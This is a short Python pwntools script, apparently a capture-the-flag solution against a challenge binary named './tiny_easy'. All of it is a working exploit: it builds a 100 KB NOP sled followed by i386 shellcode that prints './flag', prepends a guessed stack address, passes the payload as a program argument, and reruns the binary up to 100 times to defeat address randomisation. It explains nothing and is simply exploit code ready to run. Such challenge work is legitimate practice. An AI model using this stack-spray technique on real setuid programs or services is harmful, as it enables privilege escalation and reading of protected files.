from pwn import *


context.arch = "i386"
context.os = "linux"


filename = "./flag"
slide = b'\x90' * 1024 * 100 # 100 kb.128 kb is max limit for one argument.we keep some space
shellcode = asm(shellcraft.i386.linux.cat(filename))
nop_addr = 0xffbe5001 # calculated assuming a aslr offset of 4 MB .max value is ~8MB
#nop_addr = 0xffbfdfce # calculated assuming a aslr offset of 4 MB .max value is ~8MB
payload = p32(nop_addr) + slide + shellcode
assert(b'\x00' not in payload)

for i in range(100):
        p = process(argv=[payload],executable='./tiny_easy')
        try:
                output = p.recvall(timeout=2)
        except EOFError:
                output = b''
        finally:
                p.close()
        if output and b'core dumped' not in output:
                print(f"Found at {i}th run: {output}")
